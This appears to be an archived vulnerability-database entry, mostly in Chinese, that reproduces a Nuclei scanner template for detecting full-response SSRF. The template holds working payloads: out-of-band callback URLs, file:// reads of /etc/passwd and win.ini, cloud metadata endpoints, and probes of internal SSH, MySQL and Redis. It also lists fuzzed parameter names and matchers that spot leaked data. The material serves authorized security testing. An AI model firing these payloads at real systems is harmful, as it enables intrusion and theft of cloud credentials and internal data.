---
title: 'response-ssrf: Full Response SSRF Detection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: response-ssrf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssrf/response-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/LO7Bc-9ARCq7sOHU9Lmx3uwrUTNHeXR6S3qrTE3UgllplWH5ImsyoxMlrWQRHY0zCp3Z5RunlptPcuD0uks
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssrf/response-ssrf.yaml
- https://s4e.io/tools/full-response-ssrf-scanner
- https://github.com/esm-dev/esm.sh/security/advisories/GHSA-3c9r-837r-qqm4
- https://advisories.gitlab.com/golang/github.com/esm-dev/esm.sh/CVE-2025-50180/
---

# response-ssrf: Full Response SSRF Detection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/LO7Bc-9ARCq7sOHU9Lmx3uwrUTNHeXR6S3qrTE3UgllplWH5ImsyoxMlrWQRHY0zCp3Z5RunlptPcuD0uks) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：response-ssrf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: response-ssrf

info:
  name: Full Response SSRF Detection
  author: pdteam,pwnhxl,j4vaovo,AmirHossein Raeisi
  severity: high
  reference:
    - https://github.com/bugcrowd/HUNT/blob/master/ZAP/scripts/passive/SSRF.py
  metadata:
    max-request: 12
  tags: ssrf,dast,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      ssrf:
        - 'http://{{interactsh-url}}'
        - 'http://{{FQDN}}.{{interactsh-url}}'
        - 'http://{{FQDN}}@{{interactsh-url}}'
        - 'http://{{interactsh-url}}#{{FQDN}}'
        - 'http://{{RDN}}.{{interactsh-url}}'
        - 'http://{{RDN}}@{{interactsh-url}}'
        - 'http://{{interactsh-url}}#{{RDN}}'
        - 'file:////./etc/./passwd'
        - 'file:///c:/./windows/./win.ini'
        - 'http://metadata.tencentyun.com/latest/meta-data/'
        - 'http://100.100.100.200/latest/meta-data/'
        - 'http://169.254.169.254/latest/meta-data/'
        - 'http://169.254.169.254/metadata/v1'
        - 'http://127.0.0.1:22'
        - 'http://127.0.0.1:3306'
        - 'dict://127.0.0.1:6379/info'

    fuzzing:
      - part: query
        mode: single
        keys:
          - callback
          - continue
          - data
          - dest
          - dir
          - domain
          - feed
          - file
          - host
          - html
          - imgurl
          - navigation
          - next
          - open
          - out
          - page
          - path
          - port
          - redirect
          - reference
          - return
          - show
          - site
          - to
          - uri
          - url
          - val
          - validate
          - view
          - window
        fuzz:
          - "{{ssrf}}"

      - part: query
        mode: single
        values:
          - "(https|http|file)(%3A%2F%2F|://)(.*?)"
        fuzz:
          - "{{ssrf}}"

    stop-at-first-match: true
    matchers-condition: or
    matchers:

      - type: word
        part: body
        words:
          - "Interactsh Server"

      - type: regex
        part: body
        regex:
          - 'SSH-(\d.\d)-OpenSSH_(\d.\d)'

      - type: regex
        part: body
        regex:
          - '(DENIED Redis|CONFIG REWRITE|NOAUTH Authentication)'

      - type: regex
        part: body
        regex:
          - '(\d.\d.\d)(.*?)mysql_native_password'

      - type: regex
        part: body
        regex:
          - 'root:.*?:[0-9]*:[0-9]*:'

      - type: word
        part: body
        words:
          - 'for 16-bit app support'

      - type: regex
        part: body
        regex:
          - 'dns-conf\/[\s\S]+instance\/'

      - type: regex
        part: body
        regex:
          - 'app-id[\s\S]+placement\/'

      - type: regex
        part: body
        regex:
          - 'ami-id[\s\S]+placement\/'

      - type: regex
        part: body
        regex:
          - 'id[\s\S]+interfaces\/'
# digest: 490a00463044022006af276ebf6a418b1bcf9f916236906c2eb958611639ee3f9e885872aedc5ee102201dd3a6cb133d0920b1e98ae20027fe57c348a763b189a5b38ba57edb242d09e4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_response-ssrf-full-response-ssrf-detection.yaml`](../../pocs/2025/2025_response-ssrf-full-response-ssrf-detection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssrf/response-ssrf.yaml
- https://s4e.io/tools/full-response-ssrf-scanner
- https://github.com/esm-dev/esm.sh/security/advisories/GHSA-3c9r-837r-qqm4
- https://advisories.gitlab.com/golang/github.com/esm-dev/esm.sh/CVE-2025-50180/
